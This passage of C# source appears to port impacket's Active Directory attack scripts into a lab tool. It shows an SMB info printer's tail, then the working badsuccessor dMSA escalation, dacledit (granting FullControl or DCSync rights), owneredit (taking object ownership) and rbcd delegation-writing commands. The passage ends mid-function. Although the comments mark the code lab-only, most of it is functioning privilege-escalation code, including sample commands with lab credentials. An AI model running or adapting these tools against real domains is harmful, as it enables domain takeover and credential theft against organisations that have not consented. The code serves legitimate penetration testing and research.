        Console.WriteLine($"  Max write size   : {FormatSize(nego.MaxWriteSize)} ({nego.MaxWriteSize} bytes)");
        Console.WriteLine($"  Current time     : {FileTime(nego.SystemTime)}");
        if (nego.ServerStartTime != 0)
        {
            Console.WriteLine($"  Boot time        : {FileTime(nego.ServerStartTime)}");
        }

        // Print each name only when the server actually disclosed that AV pair (like impacket).
        void Av(string label, NtlmAvId id)
        {
            byte[]? value = av.Get(id);
            if (value is not null)
            {
                Console.WriteLine($"  {label}: {Utf16(value)}");
            }
        }

        Av("Name            ", NtlmAvId.NbComputerName);
        Av("Domain          ", NtlmAvId.NbDomainName);
        Av("DNS tree name   ", NtlmAvId.DnsTreeName);
        Av("DNS domain name ", NtlmAvId.DnsDomainName);
        Av("DNS host name   ", NtlmAvId.DnsComputerName);
        if (challenge.HasVersion)
        {
            Console.WriteLine($"  OS               : Windows NT {challenge.OsMajor}.{challenge.OsMinor} Build {challenge.OsBuild}");
        }

        Console.WriteLine($"  Null session     : {info.NullSession} ({NtStatus.Describe(info.NullSessionStatus)})");
        return 0;
    }

    case "badsuccessor":
    {
        // badsuccessor.py: the dMSA "BadSuccessor" technique (Windows Server 2025). Actions:
        //   search  — enumerate OUs and report identities with create/modify rights on them
        //             (the permission that enables the attack); reads nTSecurityDescriptor.
        //   add/delete/modify — create / remove / repoint a dMSA via LDAP writes.
        // LAB-ONLY. The dMSA object class only exists on a Server-2025 schema, which Samba lacks,
        // so add/modify can't complete here (the LDAP write encoding is still exercised); the
        // search path works against any DC's OU ACLs.
        if (args.Length < 2)
        {
            Console.Error.WriteLine("usage: badsuccessor <search|add|delete|modify> <domain-fqdn/user[:password]@host> [options]");
            Console.Error.WriteLine("  add    : badsuccessor add <domain-fqdn/user:pass@host> <dmsa-name> <target-ou-dn> [target-account]");
            Console.Error.WriteLine("  delete : badsuccessor delete <domain-fqdn/user:pass@host> <dmsa-name> <target-ou-dn>");
            Console.Error.WriteLine("  modify : badsuccessor modify <domain-fqdn/user:pass@host> <dmsa-name> <target-ou-dn> <target-account>");
            return 2;
        }

        string action = args[1];
        Creds _c = Creds.ResolveOrExit(args, 2, "usage: badsuccessor <search|add|delete|modify> <domain-fqdn/user[:password]@host> [options]");
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        int a0 = _c.NextIndex;
        string baseDn = "dc=" + domainFqdn.Replace(".", ",dc=");
        string bindName = _c.User.Contains('@') ? _c.User : $"{_c.User}@{domainFqdn}";
        const string DmsaGuid = "0feb936f-47b3-49f2-9386-1dedc2c23765"; // msDS-DelegatedManagedServiceAccount

        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, 389, bindName, password, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        baseDn = ldap.DefaultNamingContext ?? baseDn;

        // Resolve a sAMAccountName to its objectSid (canonical string), or "" if not found.
        string ResolveSid(string sam)
        {
            IReadOnlyList<SearchEntry> es = ldap.Search(baseDn,
                LdapFilter.AllOf(LdapFilter.PresentOf("objectClass"), LdapFilter.Equal("sAMAccountName", sam)),
                new[] { "objectSid" });
            byte[]? raw = es.Count > 0 ? es[0].GetRaw("objectSid") : null;
            return raw is null ? string.Empty : LdapSid.ToCanonical(raw);
        }

        // Resolve a SID (canonical) back to a sAMAccountName, or the SID string if unresolved.
        string ResolveName(string sidString)
        {
            IReadOnlyList<SearchEntry> es = ldap.Search(baseDn,
                LdapFilter.EqualRaw("objectSid", LdapSid.FromCanonical(sidString)), new[] { "sAMAccountName" });
            string name = es.Count > 0 ? es[0].Get("sAMAccountName") : string.Empty;
            return string.IsNullOrEmpty(name) ? sidString : name;
        }

        if (action == "search")
        {
            // Domain SID from the domain object (to exclude Domain/Enterprise Admins), like impacket.
            string domainSid = string.Empty;
            IReadOnlyList<SearchEntry> domEs = ldap.Search(baseDn,
                LdapFilter.Equal("objectClass", "domain"), new[] { "objectSid" }, LdapSearchScope.BaseObject);
            if (domEs.Count > 0 && domEs[0].GetRaw("objectSid") is { } domRaw)
            {
                domainSid = LdapSid.ToCanonical(domRaw);
            }
            IReadOnlyList<SearchEntry> ous = ldap.Search(baseDn,
                LdapFilter.Equal("objectClass", "organizationalUnit"),
                new[] { "distinguishedName", "nTSecurityDescriptor" });

            const uint relevantRights = 0x00000001 /*CreateChild*/ | 0x10000000 /*GenericAll*/
                | 0x00040000 /*WriteDACL*/ | 0x00080000 /*WriteOwner*/;
            var identityToOus = new SortedDictionary<string, SortedSet<string>>(StringComparer.OrdinalIgnoreCase);

            bool IsExcluded(string sid) =>
                sid is "S-1-5-32-544" or "S-1-5-18"
                || (!string.IsNullOrEmpty(domainSid) && sid.StartsWith(domainSid) && (sid.EndsWith("-512") || sid.EndsWith("-519")));

            void Add(string sid, string ouDn)
            {
                if (IsExcluded(sid)) return;
                string id = ResolveName(sid);
                if (!identityToOus.TryGetValue(id, out SortedSet<string>? set))
                {
                    identityToOus[id] = set = new SortedSet<string>(StringComparer.OrdinalIgnoreCase);
                }
                set.Add(ouDn);
            }

            foreach (SearchEntry ou in ous)
            {
                byte[]? sdBytes = ou.GetRaw("nTSecurityDescriptor");
                string ouDn = ou.Get("distinguishedName");
                if (sdBytes is null || string.IsNullOrEmpty(ouDn)) continue;

                LdapSecurityDescriptor sd = LdapSecurityDescriptor.Parse(sdBytes);
                foreach (LdapAce ace in sd.DaclAces)
                {
                    if (ace.AceType is not (LdapSecurityDescriptor.AccessAllowedAceType or LdapSecurityDescriptor.AccessAllowedObjectAceType))
                        continue;
                    if ((ace.Mask & relevantRights) == 0) continue;
                    // Object ACEs only count for the dMSA class or "all objects".
                    if (ace.ObjectType is { } g && g != Guid.Empty && !string.Equals(g.ToString(), DmsaGuid, StringComparison.OrdinalIgnoreCase))
                        continue;
                    Add(ace.Sid, ouDn);
                }

                if (!string.IsNullOrEmpty(sd.OwnerSid)) Add(sd.OwnerSid, ouDn);
            }

            Console.WriteLine($"BadSuccessor OU permission review on {host} ({ous.Count} OUs)");
            Console.WriteLine();
            Console.WriteLine($"{"Identity",-45} Vulnerable OUs");
            Console.WriteLine($"{new string('-', 45)} {new string('-', 30)}");
            if (identityToOus.Count == 0)
            {
                Console.WriteLine($"{"(none)",-45} (none)");
            }
            foreach ((string id, SortedSet<string> set) in identityToOus)
            {
                Console.WriteLine($"{(id.Length > 44 ? id[..44] : id),-45} {{{string.Join(", ", set)}}}");
            }
            return 0;
        }

        // add/delete/modify need a dMSA name + target OU DN.
        if (args.Length < 8)
        {
            Console.Error.WriteLine($"'{action}' needs <dmsa-name> <target-ou-dn> (see usage).");
            return 2;
        }

        string dmsaName = args[a0];
        string targetOu = args[a0 + 1];
        string dmsaDn = $"CN={dmsaName},{targetOu}";

        if (action == "delete")
        {
            LdapResult del = ldap.Delete(dmsaDn);
            Console.WriteLine(del.Success
                ? $"[+] Deleted dMSA {dmsaName}$ ({dmsaDn})"
                : $"[-] Delete failed (result {del.ResultCode}): {del.DiagnosticMessage}");
            return del.Success ? 0 : 1;
        }

        if (action == "modify")
        {
            string targetAccount = args.Length > a0 + 2 ? args[a0 + 2] : "Administrator";
            string targetDn = ResolveDn(ldap, baseDn, targetAccount);
            if (string.IsNullOrEmpty(targetDn))
            {
                Console.Error.WriteLine($"Target account not found: {targetAccount}");
                return 1;
            }

            LdapResult mod = ldap.ModifyReplace(dmsaDn, "msDS-ManagedAccountPrecededByLink",
                new[] { System.Text.Encoding.UTF8.GetBytes(targetDn) });
            Console.WriteLine(mod.Success
                ? $"[+] Repointed {dmsaName}$ msDS-ManagedAccountPrecededByLink -> {targetDn}"
                : $"[-] Modify failed (result {mod.ResultCode}): {mod.DiagnosticMessage}");
            return mod.Success ? 0 : 1;
        }

        // action == add
        string addTarget = args.Length > a0 + 2 ? args[a0 + 2] : "Administrator";
        string dns = $"{dmsaName.ToLowerInvariant()}.{domainFqdn}";
        string principalSid = ResolveSid(user);
        string addTargetDn = ResolveDn(ldap, baseDn, addTarget);

        static (string, IReadOnlyList<byte[]>) S(string t, string v) => (t, new[] { System.Text.Encoding.UTF8.GetBytes(v) });
        var attrs = new List<(string, IReadOnlyList<byte[]>)>
        {
            S("objectClass", "msDS-DelegatedManagedServiceAccount"),
            S("cn", dmsaName),
            S("sAMAccountName", $"{dmsaName}$"),
            S("dNSHostName", dns),
            S("userAccountControl", "4096"),
            S("msDS-ManagedPasswordInterval", "30"),
            S("msDS-DelegatedMSAState", "2"),
            S("msDS-SupportedEncryptionTypes", "28"),
            S("accountExpires", "9223372036854775807"),
        };
        if (!string.IsNullOrEmpty(principalSid))
        {
            byte[] sd = LdapSecurityDescriptor.BuildGroupMsaMembership(principalSid);
            attrs.Add(("msDS-GroupMSAMembership", new[] { sd }));
        }
        if (!string.IsNullOrEmpty(addTargetDn))
        {
            attrs.Add(S("msDS-ManagedAccountPrecededByLink", addTargetDn));
        }

        LdapResult add = ldap.Add(dmsaDn, attrs);
        if (add.Success)
        {
            Console.WriteLine($"[+] Created dMSA {dmsaName}$ in {targetOu} (preceded-by {addTarget})");
            return 0;
        }

        Console.Error.WriteLine($"[-] Add failed (result {add.ResultCode}): {add.DiagnosticMessage}");
        Console.Error.WriteLine("    (On a non-Server-2025 DC such as Samba the dMSA object class does not exist.)");
        return 1;
    }

    case "dacledit":
    {
        // dacledit.py: read and edit the DACL of an object's security descriptor over LDAP.
        //   read    — search the target's nTSecurityDescriptor (SD-flags control = DACL only),
        //             parse the DACL and print each ACE (type / mask / trustee / object GUID).
        //   write   — append an allowed/denied ACE granting <principal> a right, then ModifyReplace
        //             nTSecurityDescriptor (same SD-flags control). backup is written first.
        //   remove  — drop every ACE matching the built template, then ModifyReplace.
        //   backup  — dump the target's raw SD (hex) to a file.
        //   restore — push a previously backed-up SD from a file.
        // The distinctive wire artifacts are the LDAP_SERVER_SD_FLAGS control (0x04) on the search
        // and on the modify, and the re-serialized security descriptor. LAB-ONLY; see docs.
        const string daUsage = "usage: dacledit <read|write|remove|backup|restore> <domain-fqdn/user[:password]@host> <target> [principal] [rights] [ace-type] [file]\n  rights   : FullControl (default) | ResetPassword | WriteMembers | DCSync | 0x<mask>\n  ace-type : allowed (default) | denied\n  e.g. dacledit write lab.local/Administrator:'LabAdm1n!Pass'@127.0.0.1 target1 attacker DCSync";
        if (args.Length < 2)
        {
            Console.Error.WriteLine(daUsage);
            return 2;
        }

        string action = args[1];
        Creds _c = Creds.ResolveOrExit(args, 2, daUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        int a0 = _c.NextIndex;
        if (a0 >= args.Length) { Console.Error.WriteLine(daUsage); return 2; }
        string target = args[a0];
        string principal = args.Length > a0 + 1 ? args[a0 + 1] : string.Empty;
        string rights = args.Length > a0 + 2 ? args[a0 + 2] : "FullControl";
        string aceTypeArg = args.Length > a0 + 3 ? args[a0 + 3] : "allowed";
        string file = args.Length > a0 + 4 ? args[a0 + 4] : string.Empty;
        string baseDn = "dc=" + domainFqdn.Replace(".", ",dc=");
        string bindName = user.Contains('@') ? user : $"{user}@{domainFqdn}";
        bool denied = aceTypeArg.Equals("denied", StringComparison.OrdinalIgnoreCase);

        // Well-known rights -> ObjectType GUIDs (dacledit RIGHTS_GUID).
        const string ResetPasswordGuid = "00299570-246d-11d0-a768-00aa006e0529";
        const string WriteMembersGuid = "bf9679c0-0de6-11d0-a285-00aa003049e2";
        const string DcSyncGetChanges = "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2";
        const string DcSyncGetChangesAll = "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2";

        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, 389, bindName, password, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        baseDn = ldap.DefaultNamingContext ?? baseDn;

        string ResolveSid(string sam)
        {
            IReadOnlyList<SearchEntry> es = ldap.Search(baseDn,
                LdapFilter.AllOf(LdapFilter.PresentOf("objectClass"), LdapFilter.Equal("sAMAccountName", sam)),
                new[] { "objectSid" });
            byte[]? raw = es.Count > 0 ? es[0].GetRaw("objectSid") : null;
            return raw is null ? string.Empty : LdapSid.ToCanonical(raw);
        }

        string ResolveName(string sidString)
        {
            IReadOnlyList<SearchEntry> es = ldap.Search(baseDn,
                LdapFilter.EqualRaw("objectSid", LdapSid.FromCanonical(sidString)), new[] { "sAMAccountName" });
            string name = es.Count > 0 ? es[0].Get("sAMAccountName") : string.Empty;
            return string.IsNullOrEmpty(name) ? sidString : name;
        }

        // Fetch the target's DN + nTSecurityDescriptor (DACL only, via the SD-flags control).
        (string Dn, byte[]? Sd) FetchTargetSd()
        {
            IReadOnlyList<SearchEntry> es = ldap.Search(baseDn,
                LdapFilter.AllOf(LdapFilter.PresentOf("objectClass"), LdapFilter.Equal("sAMAccountName", target)),
                new[] { "distinguishedName", "nTSecurityDescriptor" },
                sdFlags: LdapConnection.SdFlagsDacl);
            if (es.Count == 0)
            {
                return (string.Empty, null);
            }

            return (es[0].Get("distinguishedName"), es[0].GetRaw("nTSecurityDescriptor"));
        }

        // Build the ACE(s) for the requested right, granted to principalSid.
        List<NtAce> BuildAces(string principalSid)
        {
            byte[] sid = LdapSid.FromCanonical(principalSid);
            NtAce Std(uint mask) => new()
            {
                AceType = denied ? NtAce.AccessDenied : NtAce.AccessAllowed,
                Mask = mask,
                Sid = sid,
            };
            NtAce Obj(uint mask, string guid) => new()
            {
                AceType = denied ? NtAce.AccessDeniedObject : NtAce.AccessAllowedObject,
                Mask = mask,
                ObjectType = new Guid(guid),
                Sid = sid,
            };

            var list = new List<NtAce>();
            if (rights.Equals("FullControl", StringComparison.OrdinalIgnoreCase))
            {
                list.Add(Std(0x000F01FF));
            }
            else if (rights.StartsWith("0x", StringComparison.OrdinalIgnoreCase))
            {
                list.Add(Std(Convert.ToUInt32(rights, 16)));
            }
            else if (rights.Equals("ResetPassword", StringComparison.OrdinalIgnoreCase))
            {
                list.Add(Obj(NtAce.AdsRightDsControlAccess, ResetPasswordGuid));
            }
            else if (rights.Equals("WriteMembers", StringComparison.OrdinalIgnoreCase))
            {
                list.Add(Obj(NtAce.AdsRightDsReadProp | NtAce.AdsRightDsWriteProp, WriteMembersGuid));
            }
            else if (rights.Equals("DCSync", StringComparison.OrdinalIgnoreCase))
            {
                list.Add(Obj(NtAce.AdsRightDsControlAccess, DcSyncGetChanges));
                list.Add(Obj(NtAce.AdsRightDsControlAccess, DcSyncGetChangesAll));
            }
            else
            {
                Console.Error.WriteLine($"Unknown rights '{rights}'.");
            }

            return list;
        }

        string DescribeMask(uint mask)
        {
            var names = new List<string>();
            foreach ((string n, uint v) in new[]
            {
                ("FullControl", 0xf01ffu), ("GenericAll", 0x10000000u), ("GenericWrite", 0x40000000u),
                ("GenericRead", 0x80000000u), ("WriteDACL", 0x00040000u), ("WriteOwner", 0x00080000u),
                ("ControlAccess", 0x00000100u), ("WriteProp", 0x00000020u), ("ReadProp", 0x00000010u),
                ("Self", 0x00000008u), ("CreateChild", 0x00000001u),
            })
            {
                if ((mask & v) == v && v != 0)
                {
                    names.Add(n);
                }
            }

            return names.Count == 0 ? "-" : string.Join(", ", names);
        }

        if (action is "read")
        {
            (string dn, byte[]? sdBytes) = FetchTargetSd();
            if (sdBytes is null)
            {
                Console.Error.WriteLine($"Target not found or no SD: {target}");
                return 1;
            }

            string filterSid = string.IsNullOrEmpty(principal) ? string.Empty : ResolveSid(principal);
            NtSecurityDescriptor sd = NtSecurityDescriptor.Parse(sdBytes);
            Console.WriteLine($"DACL of {dn} ({sd.Dacl?.Aces.Count ?? 0} ACEs)"
                + (string.IsNullOrEmpty(filterSid) ? string.Empty : $"  [filtered to {principal} / {filterSid}]"));
            int i = 0;
            foreach (NtAce ace in sd.Dacl?.Aces ?? new List<NtAce>())
            {
                string aceSid = LdapSid.ToCanonical(ace.Sid);
                if (!string.IsNullOrEmpty(filterSid) && aceSid != filterSid)
                {
                    i++;
                    continue;
                }

                string kind = ace.AceType switch
                {
                    NtAce.AccessAllowed => "ALLOW     ",
                    NtAce.AccessDenied => "DENY      ",
                    NtAce.AccessAllowedObject => "ALLOW-OBJ ",
                    NtAce.AccessDeniedObject => "DENY-OBJ  ",
                    _ => $"TYPE 0x{ace.AceType:X2} ",
                };
                string guid = ace.ObjectType is { } g ? $"  object={g}" : string.Empty;
                Console.WriteLine($"  [{i,2}] {kind} 0x{ace.Mask:X8} ({DescribeMask(ace.Mask)})  {ResolveName(aceSid)} ({aceSid}){guid}");
                i++;
            }

            return 0;
        }

        if (action is "backup")
        {
            (string dn, byte[]? sdBytes) = FetchTargetSd();
            if (sdBytes is null)
            {
                Console.Error.WriteLine($"Target not found or no SD: {target}");
                return 1;
            }

            string path = string.IsNullOrEmpty(file)
                ? System.IO.Path.Combine(System.IO.Path.GetTempPath(), $"dacledit-{DateTime.Now:yyyyMMdd-HHmmss}.bak")
                : file;
            System.IO.File.WriteAllText(path, $"{dn}\n{Convert.ToHexString(sdBytes)}");
            Console.WriteLine($"[+] Backed up DACL of {dn} ({sdBytes.Length} bytes) to {path}");
            return 0;
        }

        if (action is "restore")
        {
            if (string.IsNullOrEmpty(file) || !System.IO.File.Exists(file))
            {
                Console.Error.WriteLine("restore needs an existing <file> (as the 10th argument).");
                return 2;
            }

            string[] lines = System.IO.File.ReadAllLines(file);
            string dn = lines[0];
            byte[] sdBytes = Convert.FromHexString(lines[1].Trim());
            LdapResult res = ldap.ModifyReplace(dn, "nTSecurityDescriptor",
                new[] { sdBytes }, sdFlags: LdapConnection.SdFlagsDacl);
            Console.WriteLine(res.Success
                ? $"[+] Restored DACL on {dn}"
                : $"[-] Restore failed (result {res.ResultCode}): {res.DiagnosticMessage}");
            return res.Success ? 0 : 1;
        }

        // write / remove both need a principal.
        if (string.IsNullOrEmpty(principal))
        {
            Console.Error.WriteLine($"'{action}' needs a <principal> (the trustee getting/losing the ACE).");
            return 2;
        }

        string pSid = ResolveSid(principal);
        if (string.IsNullOrEmpty(pSid))
        {
            Console.Error.WriteLine($"Principal not found: {principal}");
            return 1;
        }

        (string targetDn, byte[]? curSd) = FetchTargetSd();
        if (curSd is null)
        {
            Console.Error.WriteLine($"Target not found or no SD: {target}");
            return 1;
        }

        NtSecurityDescriptor desc = NtSecurityDescriptor.Parse(curSd);
        desc.Dacl ??= new NtAcl();
        List<NtAce> templates = BuildAces(pSid);
        if (templates.Count == 0)
        {
            return 1;
        }

        if (action is "write")
        {
            // Backup first (mirrors dacledit), then append the ACE(s) and push.
            string backupPath = System.IO.Path.Combine(System.IO.Path.GetTempPath(), $"dacledit-{DateTime.Now:yyyyMMdd-HHmmss}.bak");
            System.IO.File.WriteAllText(backupPath, $"{targetDn}\n{Convert.ToHexString(curSd)}");
            foreach (NtAce ace in templates)
            {
                desc.Dacl.Aces.Add(ace);
            }

            LdapResult res = ldap.ModifyReplace(targetDn, "nTSecurityDescriptor",
                new[] { desc.GetData() }, sdFlags: LdapConnection.SdFlagsDacl);
            Console.WriteLine(res.Success
                ? $"[+] Granted {principal} ({pSid}) {rights} on {targetDn} (backup: {backupPath})"
                : $"[-] Modify failed (result {res.ResultCode}): {res.DiagnosticMessage}");
            return res.Success ? 0 : 1;
        }

        if (action is "remove")
        {
            int before = desc.Dacl.Aces.Count;
            bool Matches(NtAce a, NtAce t) =>
                a.AceType == t.AceType && a.Mask == t.Mask
                && LdapSid.ToCanonical(a.Sid) == LdapSid.ToCanonical(t.Sid)
                && a.ObjectType == t.ObjectType;
            desc.Dacl.Aces.RemoveAll(a => templates.Exists(t => Matches(a, t)));
            int removed = before - desc.Dacl.Aces.Count;
            if (removed == 0)
            {
                Console.WriteLine("Nothing to remove (no matching ACE).");
                return 0;
            }

            LdapResult res = ldap.ModifyReplace(targetDn, "nTSecurityDescriptor",
                new[] { desc.GetData() }, sdFlags: LdapConnection.SdFlagsDacl);
            Console.WriteLine(res.Success
                ? $"[+] Removed {removed} ACE(s) for {principal} ({pSid}) on {targetDn}"
                : $"[-] Modify failed (result {res.ResultCode}): {res.DiagnosticMessage}");
            return res.Success ? 0 : 1;
        }

        Console.Error.WriteLine($"Unknown action '{action}' (use read|write|remove|backup|restore).");
        return 2;
    }

    case "owneredit":
    {
        // owneredit.py: read or change the Owner (OwnerSid) of an AD object's security descriptor.
        //   read  — search the target's nTSecurityDescriptor (SD-flags control = OWNER only, 0x01),
        //           parse the OwnerSid and print it (SID + resolved name).
        //   write — replace OwnerSid with <new-owner>'s SID, then ModifyReplace nTSecurityDescriptor
        //           with the same OWNER-only control. Taking ownership is the precondition for then
        //           rewriting the DACL (cf. dacledit). LAB-ONLY; see docs.
        const string oeUsage = "usage: owneredit <read|write> <domain-fqdn/user[:password]@host> <target> [new-owner]\n  e.g. owneredit write lab.local/Administrator:'LabAdm1n!Pass'@127.0.0.1 target1 attacker";
        if (args.Length < 2)
        {
            Console.Error.WriteLine(oeUsage);
            return 2;
        }

        string action = args[1];
        Creds _c = Creds.ResolveOrExit(args, 2, oeUsage);
        string host = _c.Host, password = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        int a0 = _c.NextIndex;
        if (a0 >= args.Length) { Console.Error.WriteLine(oeUsage); return 2; }
        string target = args[a0];
        string newOwner = args.Length > a0 + 1 ? args[a0 + 1] : string.Empty;
        string baseDn = "dc=" + domainFqdn.Replace(".", ",dc=");
        string bindName = _c.User.Contains('@') ? _c.User : $"{_c.User}@{domainFqdn}";

        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, 389, bindName, password, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        baseDn = ldap.DefaultNamingContext ?? baseDn;

        string ResolveSid(string sam)
        {
            IReadOnlyList<SearchEntry> es = ldap.Search(baseDn,
                LdapFilter.AllOf(LdapFilter.PresentOf("objectClass"), LdapFilter.Equal("sAMAccountName", sam)),
                new[] { "objectSid" });
            byte[]? raw = es.Count > 0 ? es[0].GetRaw("objectSid") : null;
            return raw is null ? string.Empty : LdapSid.ToCanonical(raw);
        }

        string ResolveName(string sidString)
        {
            IReadOnlyList<SearchEntry> es = ldap.Search(baseDn,
                LdapFilter.EqualRaw("objectSid", LdapSid.FromCanonical(sidString)), new[] { "sAMAccountName" });
            string name = es.Count > 0 ? es[0].Get("sAMAccountName") : string.Empty;
            return string.IsNullOrEmpty(name) ? sidString : name;
        }

        // Fetch the target's DN + nTSecurityDescriptor (OWNER only, via the SD-flags control 0x01).
        IReadOnlyList<SearchEntry> hits = ldap.Search(baseDn,
            LdapFilter.AllOf(LdapFilter.PresentOf("objectClass"), LdapFilter.Equal("sAMAccountName", target)),
            new[] { "distinguishedName", "nTSecurityDescriptor" },
            sdFlags: LdapConnection.SdFlagsOwner);
        if (hits.Count == 0 || hits[0].GetRaw("nTSecurityDescriptor") is not { } sdBytes)
        {
            Console.Error.WriteLine($"Target not found or no SD: {target}");
            return 1;
        }

        string targetDn = hits[0].Get("distinguishedName");
        NtSecurityDescriptor sd = NtSecurityDescriptor.Parse(sdBytes);
        string currentOwner = LdapSid.ToCanonical(sd.OwnerSid);
        Console.WriteLine($"Target: {targetDn}");
        Console.WriteLine($"Current owner: {ResolveName(currentOwner)} ({currentOwner})");

        if (action is "read")
        {
            return 0;
        }

        if (action is not "write")
        {
            Console.Error.WriteLine($"Unknown action '{action}' (use read|write).");
            return 2;
        }

        if (string.IsNullOrEmpty(newOwner))
        {
            Console.Error.WriteLine("write needs a <new-owner> (sAMAccountName).");
            return 2;
        }

        string newOwnerSid = ResolveSid(newOwner);
        if (string.IsNullOrEmpty(newOwnerSid))
        {
            Console.Error.WriteLine($"New owner not found: {newOwner}");
            return 1;
        }

        sd.OwnerSid = LdapSid.FromCanonical(newOwnerSid);
        LdapResult res = ldap.ModifyReplace(targetDn, "nTSecurityDescriptor",
            new[] { sd.GetData() }, sdFlags: LdapConnection.SdFlagsOwner);
        Console.WriteLine(res.Success
            ? $"[+] Owner of {targetDn} set to {newOwner} ({newOwnerSid})"
            : $"[-] Modify failed (result {res.ResultCode}): {res.DiagnosticMessage}");
        return res.Success ? 0 : 1;
    }

    case "rbcd":
    {
        // rbcd.py: read/edit msDS-AllowedToActOnBehalfOfOtherIdentity (Resource-Based Constrained
        // Delegation). The attribute holds a security descriptor whose DACL lists the SIDs allowed
        // to act on behalf of other identities against the target (via S4U2Proxy).
        //   read   — list the accounts currently allowed to act on the target.
        //   write  — add an allow ACE (FullControl 0xF01FF) for <delegate-from>'s SID.
        //   remove — drop ACEs matching <delegate-from>'s SID.
        //   flush  — clear the attribute entirely.
        // Unlike dacledit/owneredit this is a plain attribute, so there is NO SD-flags control.
        // LAB-ONLY (the delegation primitive for a Kerberos RBCD attack); see docs.
        const string rbUsage = "usage: rbcd <read|write|remove|flush> <domain-fqdn/user[:password]@host> <delegate-to> [delegate-from]\n  delegate-to   : target account whose rbcd property is read/edited (a computer account ends in $)\n  delegate-from : the attacker-controlled account to grant (write/remove)\n  e.g. rbcd write lab.local/Administrator:'LabAdm1n!Pass'@127.0.0.1 'VICTIM$' 'ATTACKER$'";
        if (args.Length < 2)
        {
            Console.Error.WriteLine(rbUsage);
            return 2;
        }

        string action = args[1];
        Creds _c = Creds.ResolveOrExit(args, 2, rbUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        int a0 = _c.NextIndex;
        if (a0 >= args.Length) { Console.Error.WriteLine(rbUsage); return 2; }
        string delegateTo = args[a0];
        string delegateFrom = args.Length > a0 + 1 ? args[a0 + 1] : string.Empty;
        string baseDn = "dc=" + domainFqdn.Replace(".", ",dc=");
        string bindName = user.Contains('@') ? user : $"{user}@{domainFqdn}";
        const string RbcdAttr = "msDS-AllowedToActOnBehalfOfOtherIdentity";

        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, 389, bindName, password, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        baseDn = ldap.DefaultNamingContext ?? baseDn;

        // sAMAccountName -> (DN, SID).
        (string Dn, string Sid) GetUserInfo(string sam)
        {
            IReadOnlyList<SearchEntry> es = ldap.Search(baseDn,
                LdapFilter.AllOf(LdapFilter.PresentOf("objectClass"), LdapFilter.Equal("sAMAccountName", sam)),
                new[] { "distinguishedName", "objectSid" });
            if (es.Count == 0)
            {
                return (string.Empty, string.Empty);
            }

            byte[]? sidRaw = es[0].GetRaw("objectSid");
            return (es[0].Get("distinguishedName"), sidRaw is null ? string.Empty : LdapSid.ToCanonical(sidRaw));
        }

        string ResolveName(string sidString)
        {
            IReadOnlyList<SearchEntry> es = ldap.Search(baseDn,
                LdapFilter.EqualRaw("objectSid", LdapSid.FromCanonical(sidString)), new[] { "sAMAccountName" });
            string name = es.Count > 0 ? es[0].Get("sAMAccountName") : string.Empty;
            return string.IsNullOrEmpty(name) ? sidString : name;
        }

        (string dn, string _) = GetUserInfo(delegateTo);
        if (string.IsNullOrEmpty(dn))
        {
            Console.Error.WriteLine($"Account to modify does not exist: {delegateTo} (computer accounts end in $)");
            return 1;
        }

        // BASE-read the target's current rbcd attribute; build its SD (or an empty one if absent).
        NtSecurityDescriptor ReadSd()
        {
            IReadOnlyList<SearchEntry> es = ldap.Search(dn,
                LdapFilter.PresentOf("objectClass"), new[] { RbcdAttr }, LdapSearchScope.BaseObject);
            byte[]? raw = es.Count > 0 ? es[0].GetRaw(RbcdAttr) : null;
            if (raw is { Length: > 0 })
            {
                return NtSecurityDescriptor.Parse(raw);
            }

            // create_empty_sd(): Control 0x8004, owner BUILTIN\Administrators, empty DACL.
            return new NtSecurityDescriptor
            {
                Control = 0x8004,
                OwnerSid = LdapSid.FromCanonical("S-1-5-32-544"),
                Dacl = new NtAcl(),
            };
        }

        void PrintAllowed(NtSecurityDescriptor sd)
        {
            List<NtAce> aces = sd.Dacl?.Aces ?? new List<NtAce>();
            if (aces.Count == 0)
            {
                Console.WriteLine("  msDS-AllowedToActOnBehalfOfOtherIdentity is empty.");
                return;
            }

            Console.WriteLine("  Accounts allowed to act on behalf of other identity:");
            foreach (NtAce ace in aces)
            {
                string s = LdapSid.ToCanonical(ace.Sid);
                Console.WriteLine($"    {ResolveName(s),-20} ({s})");
            }
        }

        Console.WriteLine($"Target: {dn}");

        if (action is "read")
        {
            PrintAllowed(ReadSd());
            return 0;
        }

        if (action is "flush")
        {
            LdapResult res = ldap.ModifyReplace(dn, RbcdAttr, Array.Empty<byte[]>());
            Console.WriteLine(res.Success
                ? "[+] Delegation rights flushed."
                : $"[-] Modify failed (result {res.ResultCode}): {res.DiagnosticMessage}");
            return res.Success ? 0 : 1;
        }

        // write / remove need delegate-from.
        if (string.IsNullOrEmpty(delegateFrom))
        {
            Console.Error.WriteLine($"'{action}' needs a <delegate-from> account.");
            return 2;
        }

        (string _, string fromSid) = GetUserInfo(delegateFrom);
        if (string.IsNullOrEmpty(fromSid))
        {
            Console.Error.WriteLine($"Account to escalate does not exist: {delegateFrom}");
            return 1;
        }

        NtSecurityDescriptor sd = ReadSd();
        sd.Dacl ??= new NtAcl();

        if (action is "write")
        {
            if (sd.Dacl.Aces.Exists(a => LdapSid.ToCanonical(a.Sid) == fromSid))
            {
